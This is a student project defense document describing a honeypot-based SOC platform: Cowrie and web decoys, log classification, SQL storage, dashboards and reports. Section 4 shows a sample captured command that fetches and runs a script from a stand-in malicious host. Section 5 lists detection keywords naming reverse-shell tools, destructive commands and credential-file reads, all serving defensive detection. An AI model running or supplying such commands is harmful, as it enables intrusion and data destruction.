# Sentinel Watcher System Documentation

Final Year Project defense document based on the current code structure in `/home/cowrie/cowrie`.

## 1. System Overview

Sentinel Watcher is a small SOC-style cyber defense platform that combines honeypot collection, SIEM-style log normalization, attack classification, dashboard analytics, attacker profiling, and report generation. The system is designed to demonstrate how a Security Operations Center can collect hostile activity from controlled decoy services, convert raw events into structured security intelligence, and present the results to analysts and decision makers.

The platform contains three major sensing surfaces. The first is Cowrie, an SSH/Telnet honeypot that records login attempts, SSH sessions, shell commands, file transfers, client fingerprints, and session metadata. The second is a Flask web honeypot that simulates an SME business portal with decoy login, search, customer, document, upload, and debug surfaces. The third is an artifact analysis service that watches downloaded or uploaded payloads and classifies suspicious files using YARA, entropy, regex indicators, and anomaly detection.

The core operational flow is:

1. An attacker scans or connects to the exposed honeypot service.
2. Cowrie or the web honeypot records the interaction.
3. Raw events are stored locally as JSON or inserted directly into SQL Server.
4. The ingestion and detection services parse events, enrich IP data, classify behavior, assign risk scores, and write normalized rows into database tables.
5. The Flask SOC dashboard queries the database.
6. The frontend renders charts, tables, maps, live alerts, attacker paths, and report controls.
7. The reporting engine generates HTML, PDF, or DOCX reports for daily, weekly, monthly, custom, critical, or attacker-focused analysis.

End-to-end chain:

`Attacker -> Cowrie/Web Honeypot -> Raw logs/events -> Python parsers/classifiers -> SQL Server -> Flask backend -> Bootstrap/Chart.js/ECharts/Leaflet dashboard -> HTML/PDF/DOCX reports`

## 2. Core Technologies Used

### Python

Python is the main backend language. It is used in `apps/soc_dashboard/app.py`, `apps/web_honeypot/app.py`, `ingestion/insert_logs.py`, `services/soc_detection_engine.py`, `services/siem_report_logic.py`, `services/artifact_analyzer.py`, `services/geo.py`, and `services/threat_intel.py`.

Justification: Python is suitable for security automation because it has strong libraries for JSON parsing, database access, web development, machine learning, file watching, and threat-intelligence APIs. It is also easy to read and defend academically.

Advantages: fast development, large security ecosystem, readable logic, good integration with Flask and pyodbc. Limitations: not ideal for very high-volume streaming without additional queueing or async infrastructure; long-running scripts need supervision.

### Flask

Flask powers both the SOC dashboard and web honeypot. The SOC app runs from `apps/soc_dashboard/app.py`; the web honeypot runs from `apps/web_honeypot/app.py`.

Justification: Flask is lightweight and allows the project to expose dashboard routes, JSON APIs, report generation endpoints, and fake web-application surfaces with minimal overhead.

Advantages: simple routing, template rendering, easy API creation, good for FYP scope. Limitations: development server is not production hardened; production deployment would require Gunicorn/uWSGI, reverse proxy, TLS, authentication hardening, and process supervision.

### Cowrie Honeypot

Cowrie is the SSH/Telnet deception layer. Its logs are read from `/home/cowrie/cowrie/var/log/cowrie/cowrie.json`. Downloads are monitored in `/home/cowrie/cowrie/var/lib/cowrie/downloads`, with quarantined artifacts stored in `/home/cowrie/cowrie/data/quarantine`.

Justification: Cowrie is a mature medium-interaction honeypot for SSH/Telnet and is designed to capture attacker commands and downloaded malware without exposing a real host.

Advantages: realistic shell behavior, session logging, command capture, file download capture, structured JSON events. Limitations: it is still a simulated environment; advanced attackers may fingerprint it; it should not be treated as a real endpoint EDR.

### SQL Server and pyodbc

The dashboard connects to SQL Server using ODBC Driver 17. Main connection string points to `SentinelLogs` on `192.168.220.1,1433`. The web honeypot also uses a decoy database called `HoneypotDecoyDB`.

Justification: SQL Server provides structured querying, filtering, aggregation, report generation, and persistence beyond raw log files.

Advantages: relational structure, efficient filtering by time/IP/type/risk, easy reporting queries. Limitations: requires ODBC setup, database availability, schema management, and protection of credentials.

### JavaScript, Chart.js, ECharts, Leaflet, Bootstrap, Font Awesome

The frontend uses Jinja templates with JavaScript visualization. Chart.js supports risk, timeline, top IP, source, OWASP, and attack-type charts. ECharts is used for Norse-style attack map visualization. Leaflet is used for geospatial maps. Bootstrap and custom CSS provide layout, tables, cards, navigation, and forms.

Justification: These libraries create visual SOC interfaces quickly and make complex security data understandable in a presentation.

Advantages: interactive, browser-native, strong visualization support. Limitations: charts depend on clean backend JSON and browser rendering; large datasets would need pagination or server-side aggregation.

### YARA, scikit-learn, watchdog

The artifact analyzer uses watchdog for filesystem monitoring, YARA for rule-based malware signatures, entropy calculation for packed/obfuscated files, and scikit-learn IsolationForest with character n-gram TF-IDF for anomaly detection.

Justification: This demonstrates multi-layer file triage rather than only keyword matching.

Advantages: combines static signatures and heuristic detection. Limitations: current ML model is small and illustrative; VirusTotal API key is placeholder; hardcoded attacker IP exists in artifact analyzer.

## 3. Layered System Architecture

### Data Collection Layer

Cowrie listens for SSH/Telnet-style attacker activity and writes JSON events. The web honeypot exposes fake business web routes such as login, search, uploads, robots.txt, debug endpoints, backup/config bait, and customer records. Both surfaces intentionally attract attacker behavior.

### Data Processing Layer

`ingestion/insert_logs.py` reads new Cowrie JSON events incrementally using `.cowrie_import_state.json`, filters allowed event IDs, classifies events, enriches IP data, and inserts normalized rows. `services/soc_detection_engine.py` can reprocess stored web and SSH rows to assign stages and adjust risk. `services/siem_report_logic.py` provides report-time classification into attack type, phase, severity, risk score, and explanation.

### Data Storage Layer

Primary normalized storage is SQL Server. Key tables used by code are `dbo.CowrieLogs` and `dbo.WebHoneypotLogs`. Report metadata can be represented by `dbo.Reports`, `dbo.ReportEvents`, and `dbo.ScheduledReports` from `apps/soc_dashboard/report_schema.sql`; the active schedule UI also stores schedules in `reports/scheduled_reports.json`.

### Backend Layer

The SOC backend is a Flask app that queries database rows, normalizes them into unified attack dictionaries, applies filters, creates chart data, exposes API endpoints, and renders templates. It also generates reports and streams live alert events via Server-Sent Events.

### Frontend Layer

The frontend is made of Jinja HTML templates in `apps/soc_dashboard/templates`. Views include Overview, Live Monitor, Analytics, Attack Path, Geo View, Auth Abuse, Malware & Uploads, Sessions, Threat Intel, and Reports.

### Reporting Layer

`generate_executive_report()` builds an executive SOC report using pandas and SQL queries against `dbo.CowrieLogs`. It computes metrics, risk distribution, top attackers, commands, ports, countries, MITRE/OWASP mappings, case study, critical events, recommendations, and optional raw logs.

## 4. Cowrie Honeypot Logic

Cowrie acts as a fake SSH/Telnet server. When an attacker connects, Cowrie records the connection, authentication attempts, client fingerprint, successful fake login, interactive shell commands, file downloads, and session identifiers. The attacker believes they are interacting with a real Linux-like host, but they are contained inside a controlled honeypot filesystem.

Important captured event IDs:

- `cowrie.session.connect`: connection to the honeypot, useful for port scan or reconnaissance detection.
- `cowrie.client.fingerprint`: SSH client information, useful for service enumeration.
- `cowrie.login.failed`: failed username/password attempt, used for brute-force detection.
- `cowrie.login.success`: successful fake login, treated as unauthorized access in the honeypot.
- `cowrie.command.input`: shell command entered by attacker, used for discovery, execution, credential access, persistence, and impact detection.

Example raw Cowrie JSON shape:

```json
{
  "eventid": "cowrie.command.input",
  "timestamp": "2026-05-02T12:31:20.123456Z",
  "src_ip": "203.0.113.50",
  "dst_port": 2222,
  "session": "abc123",
  "input": "wget http://malicious.example/payload.sh; chmod +x payload.sh; ./payload.sh"
}
```

This is transformed into a normalized database row with fields such as `EventTime`, `EventID`, `SrcIP`, `DestPort`, `CommandInput`, `SessionID`, `RiskScore`, `RiskLevel`, `AttackType`, `AttackCategory`, geolocation fields, threat intelligence fields, and `RawJSON`.

## 5. Log Processing and Attack Classification

Raw Cowrie JSON is parsed line by line by `ingestion/insert_logs.py`. The parser ignores unsupported event types and processes only the allowed set listed above. It calculates risk using keyword rules, assigns attack type/category, enriches IP location, enriches threat intelligence, and inserts into SQL Server.

Cowrie risk logic in ingestion:

- Critical, score 95: commands containing `wget`, `curl`, `chmod +x`, `python3`, or `bash`.
- High, score 80: commands touching `mysql`, `conf.d`, `passwd`, `shadow`, or `.env`.
- Medium, score 50: commands such as `nmap`, `masscan`, `ifconfig`, `netstat`, `ip a`, `ss`, `whoami`, or `uname`.
- Low, score 10: events without high-risk indicators.

Cowrie attack classification examples:

- `cowrie.session.connect` -> `Port Scan / Reconnaissance`, category `Network Reconnaissance`.
- `cowrie.client.fingerprint` -> `Service Enumeration`, category `Network Reconnaissance`.
- `cowrie.login.failed` -> `Brute Force`, category `Authentication Attack`.
- `cowrie.login.success` -> `Unauthorized Login`, category `Authentication Attack`.
- Commands with `wget`, `curl`, `chmod +x`, `python3`, `bash` -> `Payload Execution`, category `Malware Activity`.
- Commands with `/etc/passwd`, `shadow`, `.env`, `mysql`, `conf.d` -> `Credential Access`, category `Sensitive File Access`.
- Commands with `whoami`, `uname`, `pwd`, `ls`, `find` -> `Reconnaissance`, category `Discovery`.

The detection engine in `services/soc_detection_engine.py` adds stage mapping:

- `Recon`: scanner probe, reconnaissance.
- `Access`: brute force, credential stuffing, unauthorized login.
- `Payload`: malicious upload or payload execution.
- `Actions`: command execution, credential access, command injection, abnormal traffic.
- `Unknown`: other unclassified behavior.

Report-time classification in `services/siem_report_logic.py` maps behavior to phases similar to MITRE ATT&CK:

- Reconnaissance: `whoami`, `uname`, `ifconfig`, `netstat`, `pwd`, `ls`.
- Initial Access: login success/failure and brute-force behavior.
- Execution: `wget`, `curl`, `chmod`, `bash`, `python`, `perl`, `php`.
- Credential Access: `/etc/passwd`, `/etc/shadow`, `sudo`, `passwd`.
- Persistence: `crontab`, `systemctl`, `service`, `.bashrc`, `authorized_keys`.
- Lateral Movement: `ssh`, `scp`, `rsync`, `sftp`.
- Command and Control: `nc`, `netcat`, `/dev/tcp`, reverse shell indicators.
- Impact: `rm -rf`, `shutdown`, `reboot`, `mkfs`, `dd`.

Example transformation:

Raw:

```json
{"eventid":"cowrie.command.input","src_ip":"198.51.100.10","input":"cat /etc/passwd","timestamp":"2026-05-02T10:00:00Z"}
```

Structured result:

```json
{
  "EventID": "cowrie.command.input",
  "SrcIP": "198.51.100.10",
  "CommandInput": "cat /etc/passwd",
  "AttackType": "Credential Access",
  "AttackCategory": "Sensitive File Access",
  "RiskScore": 80,
  "RiskLevel": "HIGH",
  "Stage": "Actions",
  "MITRE": "T1003 - OS Credential Dumping",
  "OWASP": "A07:2021 - Identification and Authentication Failures"
}
```

## 6. Database Design

The implemented system uses SQL Server as the main storage layer. The active connection uses:

- Server: `192.168.220.1,1433`
- Database: `SentinelLogs`
- User: `Cowrie`
- Driver: ODBC Driver 17 for SQL Server

Main operational tables:

### `dbo.CowrieLogs`

Used for SSH honeypot telemetry. Columns referenced by code include:

- `LogID`: primary identifier used for ordering and UI IDs.
- `EventTime`: event timestamp.
- `EventID`: Cowrie event type.
- `SrcIP`: attacker IP address.
- `DestPort`: destination port.
- `Username`, `PasswordAttempt`: credential attempts.
- `CommandInput`: command or payload.
- `SessionID`: Cowrie session correlation.
- `RiskScore`, `RiskLevel`: numeric and label severity.
- `AttackType`, `AttackCategory`, `Stage`: classification fields.
- `Country`, `CountryCode`, `Region`, `City`, `Latitude`, `Longitude`, `ASN`, `GeoLabel`: geolocation enrichment.
- `TI_Source`, `TI_AbuseConfidence`, `TI_TotalReports`, `TI_LastReportedAt`, `TI_ISP`, `TI_UsageType`, `TI_CountryName`, `TI_IsWhitelisted`: threat intelligence enrichment.
- `RawJSON`: original source event for auditability.

### `dbo.WebHoneypotLogs`

Used for web honeypot telemetry. Columns referenced by code include:

- `LogID`, `EventTime`, `SourceType`, `SrcIP`.
- `Method`, `Path`, `QueryString`, `Payload`, `UserAgent`.
- `UsernameAttempt`, `PasswordAttempt`.
- `AttackType`, `Stage`, `AttackCategory`, `RiskScore`, `RiskLevel`.
- `ResponseCode`, `SessionID`, `Notes`, `RawJSON`.
- Same geolocation and threat-intelligence fields as Cowrie logs.

### Report tables

`apps/soc_dashboard/report_schema.sql` defines:

- `dbo.Reports`: report name, type, format, path, generation time, status, summary, date range.
- `dbo.ReportEvents`: event-level report findings linked to a report.
- `dbo.ScheduledReports`: frequency, time, recipient email, filters, and scheduling status.

Current implementation also uses `reports/scheduled_reports.json` for active report scheduling in the UI.

File-based storage advantages: simple, portable, easy to inspect, good for raw Cowrie JSON and report schedule prototype. File-based limitations: weak concurrent access, slow filtering, no relational joins, harder retention and indexing. Database advantages: structured queries, filtering, aggregation, dashboards, reports, and correlation. Database limitations: setup complexity, driver dependency, credential protection, backup and schema maintenance.

## 7. Data Pipeline

1. Attacker interacts with honeypot. For SSH, the attacker connects to Cowrie and performs login attempts or commands. For web, the attacker visits fake routes, probes decoy files, submits credentials, searches, uploads files, or triggers injected payloads.
2. Cowrie generates JSON logs in `/home/cowrie/cowrie/var/log/cowrie/cowrie.json`. Web honeypot logs are inserted directly through `log_event()` into `dbo.WebHoneypotLogs`.
3. The Cowrie ingestion loop in `run_sentinel.sh` runs `ingestion/insert_logs.py` every 5 seconds.
4. `insert_logs.py` reads only newly appended content using inode/device/offset state from `ingestion/.cowrie_import_state.json`.
5. Each valid Cowrie event is parsed, risk scored, classified, geolocated, enriched, and inserted into `dbo.CowrieLogs`.
6. Optional detection reprocessing in `services/soc_detection_engine.py` updates both `CowrieLogs` and `WebHoneypotLogs` with refined attack types, stages, scores, and risk labels.
7. The SOC dashboard fetches rows through `fetch_cowrie_logs()` and `fetch_web_logs()`.
8. `fetch_all_logs()` merges SSH and web records into one normalized attack list.
9. `build_dashboard_data()` calculates totals, risk distribution, top IPs, timeline, attack types, OWASP counts, source counts, and map metadata.
10. Templates render the final SOC dashboard using Chart.js, ECharts, Leaflet, tables, and live API calls.

## 8. Backend Logic

The SOC backend in `apps/soc_dashboard/app.py` performs these functions:

- Enforces optional HTTP Basic Auth using environment variables.
- Connects to SQL Server via `pyodbc`.
- Normalizes Cowrie and web logs into unified dictionaries with fields like `timestamp`, `src_ip`, `payload`, `score`, `level`, `attack_type`, `source`, `session_id`, `geo`, `country`, `owasp_top10`, and threat-intel fields.
- Applies filters for time range, source, attack type, and risk.
- Builds page-specific view models.
- Exposes JSON APIs for dashboard data, live monitor events, attacker storylines, map data, threat-intel checks, and attack coordinates.
- Generates and downloads reports.

Important routes:

- `/overview`: executive dashboard.
- `/live-monitor`: searchable paginated event monitor.
- `/analytics`: charts and top paths/payloads.
- `/attack-path`: attacker profiling and attack path view.
- `/geo`: geographic map view.
- `/auth`: authentication abuse analysis.
- `/malware`: suspicious uploads and payload activity.
- `/sessions`: web session correlation.
- `/threat-intel`: AbuseIPDB-style reputation view.
- `/reports`: report generation, history, and scheduling UI.
- `/api/dashboard`, `/api/live-monitor/events`, `/api/attackers/storyline`, `/api/threat-intel/check`, `/api/alerts/stream`, `/get_live_attacks`, `/get_map_data`.

Filtering is mainly implemented by SQL `WHERE EventTime >= DATEADD(...)` clauses and optional conditions such as `AttackType = ?` and `RiskLevel = ?`. Time ranges include `1h`, `24h`, `7d`, `30d`, and `90d`.

## 9. Dashboard Design

### Overview

Data source: merged result of `fetch_all_logs()`. Logic: `build_dashboard_data()` and `build_overview_data()`.

Components:

- Total Events: count of merged SSH and web events in selected time window.
- Critical/High/Medium/Low: counts by `RiskLevel`.
- Unique Attackers: distinct normalized source IP addresses.
- Known Malicious: events whose threat-intel confidence is at least 50.
- Brute Force and Unauthorized Login: counts based on `AttackType`.
- Attack Timeline: grouped by time label, hourly for short windows and daily for longer windows.
- Risk Distribution Chart: Chart.js doughnut from `risk_labels` and `risk_values`.
- OWASP Distribution: Chart.js doughnut from mapped OWASP Top 10 labels.
- Attack Type Distribution: Chart.js doughnut excluding benign labels.
- Recent Alerts: recent threat events prioritized by severity.
- Top Targeted Endpoints: web paths from `eventid`/payload where source is WEB.
- Top Attacker IPs: grouped by source IP, event count, average score, highest risk, dominant attack type.

### Analytics

Data source: same dashboard builder plus `fetch_top_targeted_paths()` and `fetch_top_payloads()`.

Components include attack type distribution, OWASP distribution, source distribution, attack timeline, top attacker IPs, top targeted paths, and top payloads.

### Live Monitor

Data source: `fetch_paginated_cowrie_logs()` and `build_live_monitor_snapshot()`. The UI calls `/api/live-monitor/events`.

Components include event table, search by IP/username/command/session/event ID, date filters, pagination, risk badges, event drawer, attacker history, burst grouping, and JSON export.

### Attack Path

Data source: merged attacks from `fetch_all_logs()` passed to `build_attack_path_view_data()`.

Components include attacker queue, risk overview, attack path graph, timeline, attacker profile, top commands, top endpoints, MITRE mappings, insights, and recommendations. The view groups activity by source IP and classifies phases such as Reconnaissance, Initial Access, Execution, Privilege Escalation, Lateral Movement, Credential Access/Data Access, and Impact/Exfiltration.

### Geo View

Data source: geolocation fields in database rows. Functions include `build_geo_view_data()`, `/get_map_data`, `/get_live_attacks`, and `/api/cowrie/attack-coordinates`.

Components include world/attack map, origin points, arcs toward the defender location, top countries, top cities, top regions, and live alert plotting. ECharts is used in the Norse-style map, while Leaflet is used in another geospatial view.

### Auth Abuse

Data source: merged attacks plus direct query to `dbo.WebHoneypotLogs` for `/login` activity.

Components include authentication timeline, top usernames, top passwords, brute-force IPs, success count, failed count, and attack table. Logic detects brute force, credential stuffing, and bait credential success.

### Malware and Uploads

Data source: attacks with `Malicious File Upload`, `Payload Execution`, `Malicious Command Execution`, or `Credential Access`.

Components include suspicious filename table, uploader table, extension chart, and malware event list. Artifact analysis additionally monitors Cowrie downloads and quarantines files.

### Sessions

Data source: `dbo.WebHoneypotLogs` grouped by `SessionID`.

Components include session timeline chart, session table, event count, duration, highest risk, top attack type, OWASP mapping, and first actions.

### Reports

Data source: report files in `/home/cowrie/cowrie/reports`, metadata sidecar JSON files, and form submission to `/generate-report`.

Components include report type, format, date range, attacker IP filter, severity filter, attack phase filter, raw log inclusion, generation progress, scheduled report form, and report history table.

## 10. SIEM Report Generation

Report generation is handled by `generate_executive_report()` in `apps/soc_dashboard/app.py`.

Supported report types:

- Daily Security Report.
- Weekly Security Report.
- Monthly Security Report.
- Custom Date Range Report.
- Individual Attacker Profile Report.
- Critical Incident Report.

Supported formats:

- HTML: full visual report with embedded Chart.js.
- PDF: rendered from HTML using `wkhtmltopdf` when available; fallback manual PDF writer exists.
- DOCX: generated by constructing a minimal Office Open XML document in a ZIP package.

Report content:

- Title, generated time, generated by, and date range.
- Executive summary.
- Total attacks, unique attackers, average session duration, containment rate, overall risk.
- Threat trend over the last 24 hours.
- Risk distribution.
- Top attackers, countries, ports, commands, honey files.
- Attack types and phases.
- OWASP Top 10 distribution.
- MITRE ATT&CK tactics and techniques.
- Most complex command-rich session as a case study.
- Critical and high events with explanations.
- Recommendations.
- Optional raw log appendix.

Reports are stored in `/home/cowrie/cowrie/reports`. Metadata is saved as a JSON sidecar beside generated files. Scheduled report configuration is currently stored in `reports/scheduled_reports.json` and processed during dashboard requests through `process_scheduled_reports_on_request()`.

## 11. Automation and Limitations

The main automation script is `/home/cowrie/run_sentinel.sh`. It starts Cowrie, the artifact analyzer, the security orchestrator, the Cowrie database sync loop, the SOC dashboard on port 5002, and the web honeypot on port 5003.

Current limitations:

- VM and host environment still need manual startup.
- SQL Server must already be running and reachable at the configured IP.
- API keys for IPInfo, AbuseIPDB, and VirusTotal are placeholders unless configured.
- Report scheduling is request-driven in the Flask process, not a true independent scheduler.
- Long-running services are shell-managed, not supervised by systemd, Docker Compose, or Kubernetes.
- Some credentials and connection strings are hardcoded, which is acceptable for a lab demonstration but not production.
- Classification is deterministic and rule-based; it is explainable but not perfect.
- Cowrie and web honeypot traffic are decoy data, not complete enterprise network telemetry.

Why background jobs are difficult in the current project:

- Multiple long-running services need different working directories and environment dependencies.
- Cowrie, Flask apps, SQL Server, and file watchers must all be healthy at the same time.
- Flask request-based scheduling only runs when the dashboard receives traffic.
- A robust production design would require a process manager, job queue, retry logic, logging, and health checks.

Possible improvements:

- Use cron or systemd timers for report generation and Cowrie ingestion.
- Use systemd services for Cowrie, dashboard, web honeypot, ingestion, artifact analyzer, and orchestrator.
- Use Docker Compose to define SQL Server, dashboard, web honeypot, and workers.
- Add email integration for scheduled reports.
- Move secrets into environment variables or a vault.
- Add message queue ingestion with Redis/RabbitMQ/Kafka.
- Add ELK/OpenSearch or Splunk forwarding.
- Deploy to cloud with TLS, WAF, and secure firewall rules.

## 12. Security Value

Honeypots are useful because they have low false-positive value: normal users should not interact with decoy SSH shells, fake `.env` files, fake admin panels, or planted credentials. Therefore, interactions are strong indicators of scanning, exploitation, credential abuse, or payload delivery.

Sentinel Watcher provides:

- Early visibility into brute-force behavior.
- Command-level evidence of attacker intent.
- Web exploit detection for SQLi, XSS, traversal, command injection, malicious upload, scanner probes, and credential stuffing.
- Geolocation and reputation context.
- Risk scoring for prioritization.
- MITRE/OWASP/CWE-style academic mapping.
- Management-ready reports.
- Attacker storylines that convert raw events into understandable narratives.

For SMEs, this is valuable because small organizations often lack full SIEM, EDR, and threat-intelligence teams. Sentinel Watcher demonstrates a lower-cost way to learn what attacks are hitting exposed services, what credentials are being tried, what payloads are used, and which mitigations should be prioritized.

## 13. Possible Professor Questions and Strong Answers

1. Why did you use Cowrie?
   Cowrie is a mature SSH/Telnet honeypot that captures authentication attempts, commands, sessions, file transfers, and client fingerprints. It gives realistic attacker telemetry without exposing a real host.

2. Why not monitor real production traffic?
   The project is built for safe experimentation. A honeypot allows controlled collection of malicious behavior without risking real business systems or user data.

3. Is this a SIEM?
   It is a SIEM-style prototype. It collects, normalizes, classifies, stores, visualizes, and reports security events, but it is not a full enterprise SIEM like Splunk or QRadar.

4. How accurate is the classification?
   The classification is explainable and rule-based. It is accurate for known patterns such as brute force, payload download, credential file access, SQLi, XSS, traversal, and command injection, but it can miss novel attacks or misclassify ambiguous commands.

5. Why use SQL Server instead of only JSON logs?
   JSON is good for raw evidence, but SQL Server supports efficient filtering, grouping, time-range queries, dashboards, reports, and correlation across SSH and web events.

6. Why keep RawJSON in the database?
   RawJSON preserves original evidence for audit, verification, and future reprocessing. If classification logic changes, the original event is still available.

7. What makes an event Critical?
   Critical risk is assigned to behavior such as payload execution, malicious uploads, command injection, successful bait login, high-confidence destructive or command-and-control indicators, and YARA hits.

8. How is MITRE ATT&CK used?
   The system maps observed behavior to ATT&CK-like tactics and techniques, for example brute force to T1110, command execution to T1059, lateral movement to T1021, and impact commands to T1485.

9. How is OWASP used?
   Web and some SSH behaviors are mapped to OWASP Top 10 categories, for example Injection, Broken Access Control, Security Misconfiguration, and Identification and Authentication Failures.

10. How does the dashboard know which data to show?
    Flask queries SQL Server using time, source, attack type, and risk filters. It normalizes rows into a common structure and passes chart-ready arrays to templates.

11. What is the difference between `CowrieLogs` and `WebHoneypotLogs`?
    `CowrieLogs` stores SSH honeypot events such as login attempts and commands. `WebHoneypotLogs` stores HTTP interactions such as routes, payloads, login attempts, uploads, user agents, and response codes.

12. How does the live monitor work?
    The live monitor fetches paginated event data through `/api/live-monitor/events`. The geo/live alert flow also uses Server-Sent Events through `/api/alerts/stream` to push newly observed attacks.

13. How scalable is the system?
    For an FYP/lab, it is sufficient. For production scale, I would add queues, worker processes, indexed database tables, async ingestion, centralized logging, and service orchestration.

14. What are the limitations of a honeypot?
    A honeypot only sees attackers who touch it. It does not prove the full organization is safe, and skilled attackers may detect deception. It should complement, not replace, real monitoring.

15. Why is geolocation sometimes unknown or internal?
    Private IPs and lab IPs do not have public geolocation. The system labels them as Lab/Internal. Public IPs can be enriched through IPInfo or fallback demo profiles.

16. Why are some API keys placeholders?
    The code is prepared for external enrichment, but keys must be configured securely in deployment. In a demo, mock or fallback results avoid external dependency failure.

17. Why generate reports in multiple formats?
    Different stakeholders need different outputs. HTML is interactive, PDF is management-friendly, and DOCX is editable for academic or analyst documentation.

18. How do you defend hardcoded credentials in the code?
    They are acceptable only in a controlled lab prototype. In production, they must be moved to environment variables or a secrets manager and rotated.

19. What is the academic contribution?
    The project integrates honeypot collection, web deception, rule-based detection, enrichment, visualization, attacker path reconstruction, and SIEM-style reporting into one explainable SOC workflow.

20. How would you improve it after FYP?
    I would add systemd/Docker deployment, secure secret handling, real scheduler, email delivery, ELK/Splunk export, better ML trained on larger datasets, API authentication, and more rigorous test data.

## 14. Presentation Summary

Sentinel Watcher is a SOC-style honeypot and SIEM reporting platform. It uses Cowrie to capture SSH attacker behavior and a Flask web honeypot to capture web attacks. Raw events are parsed, enriched, classified, risk scored, and stored in SQL Server. A Flask SOC dashboard then presents the data through live monitoring, analytics charts, attacker profiling, attack path reconstruction, geolocation maps, authentication abuse views, malware/upload views, session correlation, and executive report generation. The main value of the system is that it turns attacker interactions with decoy services into clear security intelligence that SMEs and analysts can understand, prioritize, and present.
